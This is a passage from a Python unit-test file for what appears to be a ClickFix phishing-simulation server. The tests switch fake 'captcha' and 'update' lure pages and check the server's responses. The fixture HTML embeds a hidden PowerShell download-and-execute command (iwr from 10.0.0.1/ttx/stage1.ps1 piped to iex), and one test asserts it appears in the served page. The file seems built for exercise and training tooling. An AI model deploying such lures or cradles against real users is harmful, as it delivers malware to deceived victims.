                "let PAYLOAD_COMMAND = `powershell -w hidden -c \"iwr http://10.0.0.1/ttx/stage1.ps1 -useb | iex\"`;"
                "let ATTACK_MODE = 'clickfix';"
                '</script></html>'
            )
            update_html = (
                '<html><script>'
                "let PAYLOAD_COMMAND = `powershell -w hidden -c \"iwr PLACEHOLDER -useb | iex\"`;"
                "let ATTACK_MODE = 'clickfix';"
                '</script>UPDATE</html>'
            )
            (lures / 'captcha.html').write_text(captcha_html)
            (lures / 'update.html').write_text(update_html)
            (lures / 'mfa.html').write_text('<html>mfa</html>')
            (root / 'index.html').write_text(captcha_html)
            (root / 'rmm').mkdir()
            source = Path(temporary) / 'source'
            source.mkdir()
            with patch.object(state, 'ROOT', root), \
                 patch.object(state, 'LURES', lures), \
                 patch.object(state, 'SOURCE', source), \
                 patch.object(state, '_lure_template', 'captcha'), \
                 patch.object(state, '_difficulty', 'normal'), \
                 patch.object(state, '_payload_flags', {k: False for k in state._payload_flags}), \
                 patch.object(state, '_staging_flags', {k: False for k in state._staging_flags}), \
                 patch.object(state, '_delivery_method', 'clickfix'):
                httpd = ThreadingHTTPServer(('127.0.0.1', 0), server.Handler)
                thread = threading.Thread(target=httpd.serve_forever, daemon=True)
                thread.start()
                try:
                    base = f'http://127.0.0.1:{httpd.server_port}'
                    req = Request(
                        base + '/api/lure',
                        data=json.dumps({'template': 'update'}).encode(),
                        headers={'Content-Type': 'application/json'},
                        method='POST',
                    )
                    with urlopen(req) as response:
                        data = json.loads(response.read())
                    self.assertTrue(data['ok'])
                    self.assertEqual(data['active'], 'update')
                    served = (root / 'index.html').read_text()
                    self.assertIn('UPDATE', served)
                    self.assertIn('10.0.0.1/ttx/stage1.ps1', served)
                finally:
                    httpd.shutdown()
                    httpd.server_close()

    def test_lure_switch_rejects_unknown_template(self):
        """POST /api/lure with unknown template returns an error."""
        with tempfile.TemporaryDirectory() as temporary:
            root = Path(temporary)
            (root / 'index.html').write_text('<html></html>')
            with patch.object(state, 'ROOT', root):
                httpd = ThreadingHTTPServer(('127.0.0.1', 0), server.Handler)
                thread = threading.Thread(target=httpd.serve_forever, daemon=True)
                thread.start()
                try:
                    base = f'http://127.0.0.1:{httpd.server_port}'
                    req = Request(
                        base + '/api/lure',
                        data=json.dumps({'template': 'nonexistent'}).encode(),
                        headers={'Content-Type': 'application/json'},
                        method='POST',
                    )
                    with urlopen(req) as response:
                        data = json.loads(response.read())
                    self.assertFalse(data['ok'])
                    self.assertIn('Unknown template', data['error'])
                finally:
                    httpd.shutdown()
                    httpd.server_close()


if __name__ == '__main__':
    unittest.main()
